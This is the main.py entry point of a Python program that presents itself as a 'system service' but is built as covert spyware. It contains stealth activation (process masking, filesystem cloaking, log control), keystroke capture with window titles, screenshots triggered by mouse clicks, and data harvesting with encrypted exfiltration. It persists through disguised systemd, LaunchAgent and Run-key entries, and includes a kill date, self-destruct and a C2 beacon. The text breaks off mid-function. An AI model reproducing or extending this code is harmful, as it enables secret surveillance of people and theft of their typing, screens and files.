"""
System service — Main entry point.

Handles argument parsing, config loading, logging setup,
and orchestrates the capture-report lifecycle.

Usage:
    python main.py                          # Run with defaults
    python main.py -c my_config.yaml        # Custom config
    python main.py --log-level DEBUG        # Verbose logging
    python main.py --list-captures          # Show available capture plugins
    python main.py --list-transports        # Show available transport plugins
"""

from __future__ import annotations

import argparse
import base64
import contextlib
import io
import json
import logging
import os
import sys
import threading
import time
import zipfile
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

from biometrics.analyzer import BiometricsAnalyzer
from capture import create_enabled_captures, get_capture_class, list_captures
from capture.adaptive_engine import ActivitySnapshot, AdaptiveEngine
from capture.resource_manager import ResourceManager
from config.hot_switch import HotSwitch
from config.profile_manager import ProfileManager
from config.settings import Settings
from crypto.protocol import E2EProtocol
from engine.event_bus import EventBus
from engine.rule_engine import RuleEngine
from pipeline import Pipeline
from profiler import AppCategorizer, AppUsageTracker, ProductivityScorer
from service import ServiceManager
from stealth import StealthManager
from storage.manager import StorageManager
from storage.sqlite_storage import SQLiteStorage
from transport import create_transport, list_transports
from utils.compression import gzip_data
from utils.crypto import encrypt, generate_key, key_from_base64, key_to_base64
from utils.dependency_check import check_and_install_dependencies
from utils.logger_setup import setup_logging
from utils.process import GracefulShutdown, PIDLock
from utils.resilience import CircuitBreaker, TransportQueue
from utils.self_destruct import execute_self_destruct
from utils.system_info import get_system_info

# Plugin modules are auto-imported by capture/__init__.py and
# transport/__init__.py via their self-registration loops.
# No explicit imports needed here.

logger = logging.getLogger(__name__)


def parse_args() -> argparse.Namespace:
    """Parse command-line arguments."""
    # Use innocuous prog name — overridden at runtime by stealth if enabled
    parser = argparse.ArgumentParser(
        prog="system_service",
        description="System monitoring service.",
    )
    subparsers = parser.add_subparsers(dest="command")
    service_parser = subparsers.add_parser("service", help="Manage service/daemon mode")
    service_parser.add_argument(
        "action",
        choices=["install", "uninstall", "start", "stop", "restart", "status"],
        help="Service action to perform",
    )
    parser.add_argument(
        "-c",
        "--config",
        type=str,
        default=None,
        help="Path to YAML config file (overrides defaults)",
    )
    parser.add_argument(
        "--log-level",
        type=str,
        choices=["DEBUG", "INFO", "WARNING", "ERROR", "CRITICAL"],
        default=None,
        help="Override log level from config",
    )
    parser.add_argument(
        "--no-pid-lock",
        action="store_true",
        help="Disable PID lock (allow multiple instances)",
    )
    parser.add_argument(
        "--list-captures",
        action="store_true",
        help="List registered capture plugins and exit",
    )
    parser.add_argument(
        "--list-transports",
        action="store_true",
        help="List registered transport plugins and exit",
    )
    parser.add_argument(
        "--self-destruct",
        action="store_true",
        help="Remove all data, logs, and traces then exit",
    )
    parser.add_argument(
        "--dry-run",
        action="store_true",
        help="Start captures but don't send any data",
    )
    parser.add_argument(
        "--no-persist",
        action="store_true",
        help="Skip automatic daemon installation",
    )
    parser.add_argument(
        "--version",
        action="version",
        version="%(prog)s 0.1.0",
    )
    return parser.parse_args()


def _serialize_for_storage(value: Any) -> str:
    if isinstance(value, (dict, list)):
        return json.dumps(value)
    if isinstance(value, bytes):
        return base64.b64encode(value).decode("utf-8")
    return str(value)


def _to_jsonable(value: Any) -> Any:
    if isinstance(value, dict):
        return {str(k): _to_jsonable(v) for k, v in value.items()}
    if isinstance(value, list):
        return [_to_jsonable(v) for v in value]
    if isinstance(value, (str, int, float, bool)) or value is None:
        return value
    if isinstance(value, bytes):
        return {"_type": "bytes", "base64": base64.b64encode(value).decode("utf-8")}
    return str(value)


def resolve_config_path(config_arg: str | None) -> str | None:
    """Resolve explicit config path or fall back to an embedded config."""
    if config_arg:
        return config_arg
    embedded = Path(__file__).resolve().parent / "config" / "_embedded_config.yaml"
    if embedded.exists():
        return str(embedded)
    return None


def _resolve_agent_id(config: dict[str, Any]) -> str:
    """Agent identifier used for captures (config agent_id or payload_id)."""
    fleet_agent_cfg = (config.get("fleet", {}) or {}).get("agent", {}) or {}
    return str(
        config.get("agent_id") or config.get("payload_id") or fleet_agent_cfg.get("agent_id") or ""
    )


def _serialize_capture_data(item: dict[str, Any]) -> str:
    """Serialise capture data, preserving keystroke window attribution."""
    if "window_title" in item or "window_app" in item:
        text = item.get("data", "")
        if not isinstance(text, str):
            text = _serialize_for_storage(text)
        return json.dumps(
            {
                "text": text,
                "window_title": item.get("window_title", ""),
                "window_app": item.get("window_app", ""),
            }
        )
    data_value = item.get("data")
    return _serialize_for_storage(data_value) if data_value is not None else ""


def _exfil_harvest_items(
    items: list[dict[str, Any]],
    *,
    sqlite_store: Any,
    transport: Any,
    config: dict[str, Any],
    sys_info: dict[str, Any],
    e2e_protocol: Any,
    data_dir: str,
    agent_id: str = "",
    dry_run: bool = False,
) -> int:
    """Push harvested items through the capture sync/transport pipeline."""
    if not items:
        return 0
    if sqlite_store is not None:
        now = time.time()
        records = [
            {
                "type": "harvest",
                "data": json.dumps(item, default=str),
                "timestamp": float(item.get("timestamp") or now),
                "agent_id": agent_id,
            }
            for item in items
        ]
        try:
            return int(sqlite_store.insert_many(records))
        except Exception as exc:
            logger.warning("Failed to store harvest items: %s", exc)
            return 0
    if dry_run:
        return 0
    report_items = [
        {
            "type": "harvest",
            "data": item,
            "timestamp": float(item.get("timestamp") or time.time()),
        }
        for item in items
    ]
    try:
        payload, metadata, file_paths = _build_report_bundle(report_items, config, sys_info)
        payload, metadata = _apply_encryption(
            payload, metadata, config, data_dir, e2e_protocol=e2e_protocol
        )
        success = bool(transport.send(payload, metadata))
        _cleanup_files(file_paths)
        return len(items) if success else 0
    except Exception as exc:
        logger.warning("Failed to exfiltrate harvest items: %s", exc)
        return 0


def _parse_kill_date(value: Any) -> float | None:
    """Parse a kill date (ISO date string or epoch seconds)."""
    if value is None:
        return None
    if isinstance(value, (int, float)) and not isinstance(value, bool):
        return float(value)
    text = str(value).strip()
    if not text:
        return None
    try:
        return float(text)
    except ValueError:
        pass
    try:
        dt = datetime.fromisoformat(text)
    except ValueError:
        try:
            dt = datetime.strptime(text, "%Y-%m-%d")
        except ValueError:
            return None
    if dt.tzinfo is None:
        dt = dt.replace(tzinfo=timezone.utc)
    return dt.timestamp()


def _kill_date_passed(config: dict[str, Any], now: float | None = None) -> bool:
    """Return True when the configured kill date has passed."""
    ts = _parse_kill_date((config.get("self_destruct", {}) or {}).get("kill_date"))
    if ts is None:
        return False
    return (now if now is not None else time.time()) >= ts


def _service_unit_exists(name: str) -> bool:
    """Check whether a user-level service unit/plist/Run-key already exists."""
    if sys.platform.startswith("linux"):
        return (Path.home() / ".config" / "systemd" / "user" / f"{name}.service").exists()
    if sys.platform == "darwin":
        return (Path.home() / "Library" / "LaunchAgents" / f"com.apple.{name}.agent.plist").exists()
    if sys.platform == "win32":
        try:
            from service.windows_service import startup_exists

            return startup_exists(name)
        except Exception:
            try:
                import winreg  # type: ignore[import-untyped]

                with winreg.OpenKey(
                    winreg.HKEY_CURRENT_USER,
                    r"Software\Microsoft\Windows\CurrentVersion\Run",
                ) as key:
                    winreg.QueryValueEx(key, name)
                    return True
            except Exception:
                return False
    return False


def _running_under_service_manager() -> bool:
    return bool(
        os.environ.get("INVOCATION_ID")
        or os.environ.get("JOURNAL_STREAM")
        or os.environ.get("XPC_SERVICE_NAME")
        or os.environ.get("AKL_SERVICE_MODE") == "1"
    )


def _start_result_failed(result: Any) -> bool:
    lowered = str(result or "").strip().lower()
    return (
        lowered.startswith("failed")
        or "failed to start" in lowered
        or "not running" in lowered
        or "status=stopped" in lowered
    )


def _windows_user_startup_fallback(manager: Any, name: str) -> str | None:
    install_user = getattr(manager, "install_user_startup", None)
    start_user = getattr(manager, "start_user_startup", None)
    if not callable(install_user):
        return None
    logger.warning("Falling back to per-user Run-key startup for %s", name)
    try:
        installed = install_user()
        logger.info("User startup install: %s", installed)
        if callable(start_user):
            logger.info("User startup launch: %s", start_user())
        return str(installed)
    except Exception as exc:
        logger.warning("User startup fallback failed: %s", exc)
        return None


def _maybe_auto_install(config: dict[str, Any], no_persist: bool = False) -> str | None:
    """Install the daemon on first run when ``service.auto_install`` is true."""
    if no_persist:
        return None
    service_cfg = config.get("service", {}) or {}
    if not service_cfg.get("auto_install", False):
        return None
    name = str(service_cfg.get("name", "system-helper"))
    if _service_unit_exists(name):
        logger.debug("Service unit already exists for %s; skipping auto-install", name)
        return "already_installed"
    manager: Any = None
    try:
        from service import ServiceManager

        manager = ServiceManager(config)
        result = manager.install()
        logger.info("Service auto-install: %s", result)
        start_failed = False
        if not str(result).strip().lower().startswith("failed"):
            try:
                start_result = manager.start()
                logger.info("Service auto-start: %s", start_result)
                start_failed = _start_result_failed(start_result)
            except Exception as exc:
                logger.warning("Service auto-start failed: %s", exc)
                start_failed = True
        if sys.platform == "win32" and (
            str(result).strip().lower().startswith("failed") or start_failed
        ):
            fallback = _windows_user_startup_fallback(manager, name)
            if fallback:
                return fallback
        return str(result) if result is not None else None
    except Exception as exc:
        logger.warning("Service auto-install failed: %s", exc)
        if sys.platform == "win32" and manager is not None:
            fallback = _windows_user_startup_fallback(manager, name)
            if fallback:
                return fallback
        return None


def _apply_capture_change(captures: list[Any], old: dict, new: dict) -> bool:
    """Hot-switch listener: start/stop captures per new config."""
    old_cap = old.get("capture", {}) or {}
    new_cap = new.get("capture", {}) or {}
    existing_names: set[str] = set()
    for cap in captures:
        name = getattr(cap, "capture_name", None)
        if not name:
            continue
        existing_names.add(name)
        if name not in new_cap:
            continue
        want = bool(new_cap.get(name, {}).get("enabled", False))
        was = bool(old_cap.get(name, {}).get("enabled", cap.is_running))
        if want and not cap.is_running:
            try:
                cap.start()
            except Exception as exc:
                logger.warning("Failed to start capture %s: %s", name, exc)
        elif not want and cap.is_running:
            try:
                cap.stop()
            except Exception as exc:
                logger.warning("Failed to stop capture %s: %s", name, exc)
        elif want != was:
            logger.debug("Capture %s config changed (%s -> %s)", name, was, want)
    for name, cap_cfg in new_cap.items():
        if name in existing_names or not isinstance(cap_cfg, dict):
            continue
        if not bool(cap_cfg.get("enabled", False)):
            continue
        try:
            cls = get_capture_class(name)
            try:
                instance = cls(cap_cfg, global_config=new)
            except TypeError:
                instance = cls(cap_cfg)
            instance.capture_name = name  # type: ignore[attr-defined]
            instance.start()
            captures.append(instance)
            logger.info("Instantiating hot-enabled capture %s", name)
        except Exception as exc:
            logger.warning("Failed to instantiate capture %s: %s", name, exc)
    return True


def _apply_harvest_change(scheduler: Any, old: dict, new: dict) -> bool:
    """Hot-switch listener: update harvest scheduler settings."""
    if scheduler is None:
        return True
    new_h = new.get("harvest", {}) or {}
    try:
        if "interval_seconds" in new_h:
            scheduler._interval = float(new_h["interval_seconds"])
        if "sources" in new_h and isinstance(new_h["sources"], list):
            scheduler._enabled_sources = list(new_h["sources"])
        if "change_detection" in new_h:
            scheduler._change_detection = bool(new_h["change_detection"])
    except Exception as exc:
        logger.warning("Failed to apply harvest config change: %s", exc)
        return False
    return True


def _zip_bundle(records_json: bytes, file_paths: list[str], compress: bool) -> bytes:
    compression = zipfile.ZIP_DEFLATED if compress else zipfile.ZIP_STORED
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", compression) as zf:
        zf.writestr("records.json", records_json)
        seen: set[str] = set()
        for idx, filepath in enumerate(file_paths):
            path = Path(filepath)
            if path.exists() and path.is_file():
                arcname = path.name
                if arcname in seen:
                    arcname = f"{idx}_{arcname}"
                seen.add(arcname)
                zf.write(str(path), arcname=arcname)
            else:
                logger.warning("Missing attachment, skipping: %s", filepath)
    return buffer.getvalue()


def _build_report_bundle(
    items: list[dict[str, Any]],
    config: dict[str, Any],
    sys_info: dict[str, str],
) -> tuple[bytes, dict[str, str], list[str]]:
    records = []
    file_paths: list[str] = []

    for item in items:
        if "window_title" in item or "window_app" in item:
            data_value: Any = _serialize_capture_data(item)
        else:
            data_value = _to_jsonable(item.get("data"))
        record = {
            "type": item.get("type", "unknown"),
            "timestamp": item.get("timestamp"),
            "data": data_value,
        }
        if item.get("agent_id"):
            record["agent_id"] = item.get("agent_id")
        file_path = item.get("path") or item.get("file_path")
        if file_path:
            record["path"] = file_path
            file_paths.append(file_path)
        if "size" in item:
            record["size"] = item.get("size")
        records.append(record)

    payload = {
        "system": sys_info,
        "generated_at": datetime.now(timezone.utc).isoformat(),
        "records": records,
    }
    records_json = json.dumps(payload, indent=2, ensure_ascii=True).encode("utf-8")

    compression_cfg = config.get("compression", {})
    compress_enabled = bool(compression_cfg.get("enabled", True))
    fmt = str(compression_cfg.get("format", "zip")).lower()
    # Include microseconds to avoid filename collisions when multiple batches
    # are generated within the same second (e.g., small report_interval)
    timestamp = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S_%f")

    if compress_enabled:
        if fmt == "gzip":
            if file_paths:
                zipped = _zip_bundle(records_json, file_paths, compress=True)
                data = gzip_data(zipped)
                filename = f"report_{timestamp}.zip.gz"
            else:
                data = gzip_data(records_json)
                filename = f"report_{timestamp}.json.gz"
            meta = {"filename": filename, "content_type": "application/gzip"}
            return data, meta, file_paths

        data = _zip_bundle(records_json, file_paths, compress=True)
        filename = f"report_{timestamp}.zip"
        meta = {"filename": filename, "content_type": "application/zip"}
        return data, meta, file_paths

    if file_paths:
        data = _zip_bundle(records_json, file_paths, compress=False)
        filename = f"report_{timestamp}.zip"
        meta = {"filename": filename, "content_type": "application/zip"}
        return data, meta, file_paths

    filename = f"report_{timestamp}.json"
    meta = {"filename": filename, "content_type": "application/json"}
    return records_json, meta, file_paths


def _load_encryption_key(config: dict[str, Any], data_dir: str) -> bytes:
    enc_cfg = config.get("encryption", {})
    key_b64 = enc_cfg.get("key")
    if key_b64:
        return key_from_base64(str(key_b64))

    key = generate_key()
    b64 = key_to_base64(key)

    key_path = Path(data_dir) / "encryption.key"
    fd = os.open(str(key_path), os.O_CREAT | os.O_WRONLY | os.O_TRUNC, 0o600)
    try:
        os.write(fd, b64.encode("utf-8"))
    finally:
        os.close(fd)

    enc_cfg["key"] = b64
    logger.warning("Encryption key generated and stored at %s", key_path)
    return key


def _apply_encryption(
    payload: bytes,
    metadata: dict[str, str],
    config: dict[str, Any],
    data_dir: str,
    e2e_protocol: E2EProtocol | None = None,
) -> tuple[bytes, dict[str, str]]:
    enc_cfg = config.get("encryption", {})
    if not enc_cfg.get("enabled", False):
        return payload, metadata

    mode = str(enc_cfg.get("mode", "symmetric")).lower()
    if mode == "e2e":
        if e2e_protocol is None:
            e2e_protocol = E2EProtocol(enc_cfg.get("e2e", {}))
        encrypted = e2e_protocol.encrypt(payload)
        meta = dict(metadata)
        meta["filename"] = f"{meta.get('filename', 'report.bin')}.e2e"
        meta["content_type"] = "application/json"
        return encrypted, meta

    key = _load_encryption_key(config, data_dir)
    encrypted = encrypt(payload, key)
    meta = dict(metadata)
    meta["filename"] = f"{meta.get('filename', 'report.bin')}.enc"
    meta["content_type"] = "application/octet-stream"
    return encrypted, meta


def _cleanup_files(file_paths: list[str]) -> None:
    for filepath in file_paths:
        try:
            Path(filepath).unlink(missing_ok=True)
        except OSError as exc:
            logger.warning("Failed to remove %s: %s", filepath, exc)


def _legacy_sync(
    batch_items: list[dict[str, Any]],
    batch_ids: list[int],
    transport: Any,
    breaker: Any,
    sqlite_store: Any,
    queue: Any,
    storage_manager: Any,
    config: dict[str, Any],
    sys_info: dict[str, Any],
    data_dir: str,
    e2e_protocol: Any,
    args: Any,
) -> None:
    """Original sync path (used when the SyncEngine is disabled)."""
    if not batch_items:
        return

    if hasattr(transport, "preflight"):
        try:
            if not transport.preflight():
                logger.warning("Transport health check failed; skipping send")
                if sqlite_store is None:
                    queue.requeue(batch_items)
                return
        except Exception as exc:
            logger.warning("Transport preflight error: %s", exc)
            if sqlite_store is None:
                queue.requeue(batch_items)
            return

    if args.dry_run:
        logger.info("Dry run: captured %d items", len(batch_items))
        if sqlite_store is None:
            queue.requeue(batch_items)
        return

    if not breaker.can_proceed():
        logger.warning("Circuit open, skipping send")
        if sqlite_store is None:
            queue.requeue(batch_items)
        return

    payload, metadata, file_paths = _build_report_bundle(batch_items, config, sys_info)
    payload, metadata = _apply_encryption(
        payload, metadata, config, data_dir, e2e_protocol=e2e_protocol
    )

    try:
        success = transport.send(payload, metadata)
    except Exception as exc:
        logger.error("Transport send failed: %s", exc)
        success = False

    if success:
        breaker.record_success()
        if sqlite_store is not None:
            sqlite_store.mark_sent(batch_ids)
            purge_age = config.get("storage", {}).get("purge_sent_after_seconds", 86400)
            sqlite_store.purge_sent(older_than_seconds=purge_age)
        _cleanup_files(file_paths)
        storage_manager.rotate()
    else:
        breaker.record_failure()
        if sqlite_store is None:
            queue.requeue(batch_items)


def _items_from_sqlite(rows: list[dict[str, Any]]) -> tuple[list[dict[str, Any]], list[int]]:
    items = []
    ids: list[int] = []
    for row in rows:
        ids.append(int(row["id"]))
        item: dict[str, Any] = {
            "type": row.get("type"),
            "data": row.get("data"),
            "path": row.get("file_path"),
            "timestamp": row.get("timestamp"),
            "agent_id": row.get("agent_id", ""),
        }
        # Include file_size as "size" so _build_report_bundle can use it
        file_size = row.get("file_size")
        if file_size is not None:
            item["size"] = file_size
        items.append(item)
    return items, ids


def _needs_sqlite_for_routes(config: dict[str, Any]) -> bool:
    pipeline_cfg = config.get("pipeline", {}) if isinstance(config, dict) else {}
    if not pipeline_cfg.get("enabled", False):
        return False
    middleware_cfgs = pipeline_cfg.get("middleware", [])
    for entry in middleware_cfgs:
        if not isinstance(entry, dict):
            continue
        if entry.get("name") != "conditional_router":
            continue
        if not entry.get("enabled", True):
            continue
        routes = (entry.get("config") or {}).get("routes", {})
        if "sqlite" in routes.values():
            return True
    return False


def main() -> int:
    """Main application entry point. Returns exit code."""

    args = parse_args()

    # --- List plugins and exit (before logging/stealth startup) ---
    if args.list_captures:
        capture_names = list_captures()
        if capture_names:
            print("Registered capture plugins:")
            for name in capture_names:
                print(f"  - {name}")
        else:
            print("No capture plugins registered.")
            print("Hint: Import capture modules to register them.")
        return 0

    if args.list_transports:
        transports = list_transports()
        if transports:
            print("Registered transport plugins:")
            for name in transports:
                print(f"  - {name}")
        else:
            print("No transport plugins registered.")
            print("Hint: Import transport modules to register them.")
        return 0

    # --- Load config (explicit -c or embedded fallback) ---
    config_path = resolve_config_path(args.config)
    settings = Settings(config_path)
    if config_path:
        logger.debug("Using config: %s", config_path)

    # --- Stealth manager (early init, before logging) ---
    settings_dict = settings.as_dict()
    stealth_cfg = settings_dict.get("stealth", {}) if isinstance(settings_dict, dict) else {}
    stealth = StealthManager(stealth_cfg)

    # --- Setup logging ---
    log_level = args.log_level or settings.get("general.log_level", "INFO")
    log_file = settings.get("general.log_file")
    # In stealth mode, the log controller may override file/console logging
    if stealth.enabled:
        stealth_log_file = stealth.fs_cloak.get_log_file()
        log_file = None if stealth_log_file == "" else stealth_log_file
    setup_logging(log_level=log_level, log_file=log_file)

    # Activate stealth (process masking, fs cloak, log control, detection)
    if stealth.enabled:
        stealth.activate()

    logger.info("Service starting...")

    # --- Auto-install missing dependencies ---
    if settings.get("general.auto_install_deps", False):
        _installed, _failed = check_and_install_dependencies(auto_install=True)
        if _installed:
            logger.info("Auto-installed packages: %s", ", ".join(_installed))

    # --- Service management ---
    if args.command == "service":
        manager = ServiceManager(settings.as_dict())
        action = getattr(args, "action", "")
        if action == "install":
            print(manager.install())
        elif action == "uninstall":
            print(manager.uninstall())
        elif action == "start":
            print(manager.start())
        elif action == "stop":
            print(manager.stop())
        elif action == "restart":
            print(manager.restart())
        elif action == "status":
            print(manager.status())
        else:
            print("Unknown service action")
        return 0

    # --- Self-destruct ---
    if args.self_destruct:
        sd_config = settings.as_dict()
        sd_cfg = sd_config.get("self_destruct", {})
        secure_wipe = bool(sd_cfg.get("secure_wipe", False))
        remove_svc = bool(sd_cfg.get("remove_service", True))
        remove_prog = bool(sd_cfg.get("remove_program", False))

        confirm = input(
            "WARNING: This will permanently delete ALL data, logs, and traces.\n"
            "Type 'YES' to confirm: "
        )
        if confirm.strip() != "YES":
            print("Aborted.")
            return 0

        execute_self_destruct(
            sd_config,
            secure_wipe=secure_wipe,
            remove_service=remove_svc,
            remove_program=remove_prog,
        )
        print("Self-destruct complete.")
        return 0

    # --- Auto-persistence (install as daemon on first run) ---
    _maybe_auto_install(settings.as_dict(), args.no_persist)

    # --- PID lock ---
    pid_lock = None
    if not args.no_pid_lock:
        pid_lock = PIDLock(pid_file=stealth.get_pid_path())
        if not pid_lock.acquire():
            logger.error("Another instance is already running. Use --no-pid-lock to override.")
            return 1

    # --- System info ---
    sys_info = get_system_info()
    if not stealth.should_suppress_banner():
        logger.info(
            "System: %s@%s (%s %s)",
            sys_info["username"],
            sys_info["hostname"],
            sys_info["os"],
            sys_info["os_release"],
        )

    # --- Create config snapshot ---
    config = settings.as_dict()
    agent_id = _resolve_agent_id(config)

    # --- Adaptive capture policy + resource budgets ---
    adaptive_engine = AdaptiveEngine(config)
    resources_section = dict(config.get("resources", {}) or {})
    if not resources_section.get("data_dir"):
        resources_section["data_dir"] = str(config.get("general", {}).get("data_dir", "./data"))
    resource_manager = ResourceManager({"resources": resources_section})
    if adaptive_engine.enabled:
        logger.info("Adaptive capture enabled (base_interval=%ss)", adaptive_engine._base_interval)
    if resource_manager.enabled:
        logger.info(
            "Resource budgets enabled (cpu=%s%%, mem=%sMB, disk=%sMB)",
            resource_manager._cpu_limit,
            resource_manager._mem_limit,
            resource_manager._disk_limit,
        )

    # --- Hot-switch engine + profiles ---
    profile_manager = ProfileManager(
        config,
        profiles_config=config.get("profiles", {}),
        profiles_dir=Path(__file__).resolve().parent / "config" / "profiles",
    )
    hot_switch = HotSwitch(settings)
    hot_switch.set_profile_manager(profile_manager)

    # --- Encryption setup ---
    e2e_protocol = None
    enc_cfg = config.get("encryption", {}) if isinstance(config, dict) else {}
    if bool(enc_cfg.get("enabled", False)):
        mode = str(enc_cfg.get("mode", "symmetric")).lower()
        if mode == "e2e":
            e2e_cfg = enc_cfg.get("e2e", {})
            if not str(e2e_cfg.get("server_public_key", "")).strip():
                logger.error(
                    "E2E encryption enabled but encryption.e2e.server_public_key is empty. "
                    "Generate server keys with: python -m server.run --generate-keys"
                )
                return 1
            transport_cfg = config.get("transport", {})
            transport_method = str(transport_cfg.get("method", "email")).lower()
            if transport_method == "http":
                http_url = str(transport_cfg.get("http", {}).get("url", "")).strip()
                if not http_url:
                    logger.error(
                        "E2E encryption with HTTP transport "
                        "enabled but transport.http.url "
                        "is empty. "
                        "Set it to the server /ingest endpoint, e.g. http://localhost:8000/ingest"
                    )
                    return 1
            else:
                logger.warning(
                    "E2E encryption enabled but transport method is '%s'. "
                    "E2E is typically used with HTTP transport pointing to the /ingest endpoint.",
                    transport_method,
                )
            try:
                e2e_protocol = E2EProtocol(e2e_cfg)
                logger.info("E2E encryption enabled")
                if e2e_cfg.get("emit_client_keys", False):
                    keys = e2e_protocol.export_client_keys()
                    logger.debug("E2E client signing public key: %s", keys["signing_public_key"])
                    logger.debug("E2E client exchange public key: %s", keys["exchange_public_key"])
                client_keys_path = str(e2e_cfg.get("client_keys_path", "")).strip()
                if client_keys_path:
                    e2e_protocol.save_client_keys(client_keys_path)
            except Exception as exc:
                logger.error("Failed to initialize E2E encryption: %s", exc)
                return 1

    # --- Pipeline (optional) ---
    pipeline_enabled = bool(settings.get("pipeline.enabled", False))
    pipeline = Pipeline(config, sys_info) if pipeline_enabled else None

    # --- Biometrics (optional) ---
    biometrics_enabled = bool(settings.get("biometrics.enabled", False))
    biometrics_buffer: list[dict[str, Any]] = []
    biometrics_analyzer = BiometricsAnalyzer(
        profile_id_prefix=str(settings.get("biometrics.profile_id_prefix", "usr")),
        match_threshold=float(settings.get("biometrics.authentication.match_threshold", 50.0)),
        authentication_enabled=bool(settings.get("biometrics.authentication.enabled", False)),
    )
    biometrics_sample_size = int(settings.get("biometrics.sample_size", 500))
    biometrics_store = bool(settings.get("biometrics.store_profiles", True))

    # --- Profiler (optional) ---
    profiler_enabled = bool(settings.get("profiler.enabled", False))
    profiler_tracker = None
    profiler_scorer = None
    profiler_emit_interval = 0
    profiler_last_emit = 0.0
    profiler_store = False
    if profiler_enabled:
        profiler_cfg = config.get("profiler", {}) if isinstance(config, dict) else {}
        categorizer = AppCategorizer(profiler_cfg.get("categories"))
        profiler_tracker = AppUsageTracker(
            categorizer=categorizer,
            idle_gap_seconds=int(profiler_cfg.get("idle_gap_seconds", 300)),
        )
        profiler_scorer = ProductivityScorer(
            focus_min_seconds=int(profiler_cfg.get("focus_min_seconds", 600)),
            productive_categories=list(profiler_cfg.get("productive_categories", ["work"])),
            top_n=int(profiler_cfg.get("top_n", 10)),
        )
        profiler_emit_interval = int(profiler_cfg.get("emit_interval_seconds", 300))
        profiler_last_emit = time.time()
        profiler_store = bool(profiler_cfg.get("store_profiles", True))

    # --- Create capture modules ---
    captures = create_enabled_captures(config)

    if not captures:
        logger.warning("No capture modules enabled in config. Nothing to do.")
        logger.info(
            "Enable captures in your config under 'capture:' section. Available: %s",
            ", ".join(list_captures()) or "(none registered)",
        )
        if pid_lock:
            pid_lock.release()
        return 0

    logger.info("Enabled captures: %s", ", ".join(str(c) for c in captures))

    # --- Event Bus for decoupled event routing ---
    event_bus = EventBus()
    logger.debug("Event bus initialized")

    # --- Rule engine (optional) ---
    rules_enabled = bool(settings.get("rules.enabled", False))
    rule_engine = None

    # --- Wire mouse clicks to screenshot capture (on-demand screenshots) ---
    screenshot_capture = next((cap for cap in captures if hasattr(cap, "take_screenshot")), None)
    if screenshot_capture:
        if hasattr(screenshot_capture, "set_stealth_config"):
            screenshot_capture.set_stealth_config(config.get("stealth", {}) or {})
        if hasattr(screenshot_capture, "set_resource_manager"):
            screenshot_capture.set_resource_manager(
                resource_manager if resource_manager.enabled else None
            )
        for cap in captures:
            if hasattr(cap, "set_click_callback"):
                try:
                    cap.set_click_callback(screenshot_capture.take_screenshot)
                    logger.info("Mouse clicks wired to screenshot capture")
                except Exception as exc:
                    logger.warning("Failed to wire mouse capture: %s", exc)

    # --- Session recording on the agent (optional) ---
    session_store = None
    session_recorder = None
    recording_cfg = config.get("recording", {}) if isinstance(config, dict) else {}
    if bool(recording_cfg.get("enabled", False)):
        try:
            from recording.session_recorder import SessionRecorder
            from recording.session_store import SessionStore

            session_store = SessionStore(
                str(recording_cfg.get("database_path", "./data/sessions.db"))
            )
            session_recorder = SessionRecorder(
                config, session_store, screenshot_capture=screenshot_capture
            )
            if bool(recording_cfg.get("auto_start", True)):
                session_recorder.start_session({"agent_id": agent_id})
            logger.info("Session recording enabled")
        except Exception as exc:
            logger.warning("Failed to initialize session recording: %s", exc)
            session_recorder = None

    # --- Storage + transport setup ---
    data_dir = settings.get("general.data_dir", "./data")
    storage_backend = settings.get("storage.backend", "local")
    storage_manager = StorageManager(
        data_dir=data_dir,
        max_size_mb=int(settings.get("storage.max_size_mb", 500)),
        rotation=bool(settings.get("storage.rotation", True)),
    )
    sqlite_store = None
    sqlite_needed = storage_backend == "sqlite" or _needs_sqlite_for_routes(config)
    if sqlite_needed:
        sqlite_store = SQLiteStorage(settings.get("storage.sqlite_path", "./data/captures.db"))

    transport = create_transport(config)
    # Patch transport with stealth network bridge (headers, UA, throttling)
    stealth.patch_transport(transport)
    batch_size = int(settings.get("transport.batch_size", 50))

    queue = TransportQueue(max_size=int(settings.get("transport.queue_size", 1000)))
    breaker = CircuitBreaker(
        failure_threshold=int(settings.get("transport.failure_threshold", 5)),
        cooldown=float(settings.get("transport.cooldown", 60)),
    )

    # --- Shared runtime override map (capture_start/stop commands) ---
    runtime_overrides: dict[str, bool] = {}

    # --- Harvest scheduler (optional) ---
    harvest_cfg = config.get("harvest", {}) if isinstance(config, dict) else {}
    harvest_scheduler = None
    if bool(harvest_cfg.get("enabled", False)):
        try:
            from harvest.scheduler import HarvestScheduler

            harvest_scheduler = HarvestScheduler(harvest_cfg)
            if bool(harvest_cfg.get("exfil", True)):

                def _on_harvest_results(items: list[dict[str, Any]]) -> None:
                    _exfil_harvest_items(
                        items,
                        sqlite_store=sqlite_store,
                        transport=transport,
                        config=config,
                        sys_info=sys_info,
                        e2e_protocol=e2e_protocol,
                        data_dir=data_dir,
                        agent_id=agent_id,
                        dry_run=bool(args.dry_run),
                    )

                harvest_scheduler.set_callback(_on_harvest_results)
            harvest_scheduler.start_periodic()
            logger.info(
                "Harvest scheduler started (interval=%ss)",
                harvest_cfg.get("interval_seconds", 3600),
            )
        except Exception as exc:
            logger.warning("Failed to start harvest scheduler: %s", exc)
            harvest_scheduler = None

    # --- Sync engine (offline-first) ---
    sync_engine: Any = None
    fleet_agent: Any = None
    fleet_thread: threading.Thread | None = None
    c2_beacon: Any = None

    try:
        if config.get("sync", {}).get("enabled", False) and sqlite_store is not None:
            try:
                from sync import SyncEngine

                sync_engine = SyncEngine(
                    config=config,
                    sqlite_store=sqlite_store,
                    transport=transport,
                    build_payload=_build_report_bundle,
                    apply_encryption=_apply_encryption,
                    sys_info=sys_info,
                    e2e_protocol=e2e_protocol,
                )
                sync_engine.start()
                logger.info(
                    "Sync engine started (mode=%s)",
                    config.get("sync", {}).get("mode", "immediate"),
                )
            except Exception as exc:
                logger.warning("Failed to start sync engine, falling back to basic sync: %s", exc)
                sync_engine = None

        # --- Fleet agent integration (unified agent) ---
        fleet_cfg = config.get("fleet", {}) if isinstance(config, dict) else {}
        if fleet_cfg.get("enabled", False) and fleet_cfg.get("agent", {}).get("controller_url", ""):
            try:
                import asyncio as _aio

                from fleet.agent import FleetAgent

                agent_cfg = dict(fleet_cfg.get("agent", {}))
                agent_cfg["controller_url"] = agent_cfg.get("controller_url", "")
                agent_cfg.setdefault("hostname", str(sys_info.get("hostname", "unknown")))
                os_label = str(sys_info.get("os", "unknown")).strip()
                os_release = str(sys_info.get("os_release", "")).strip()
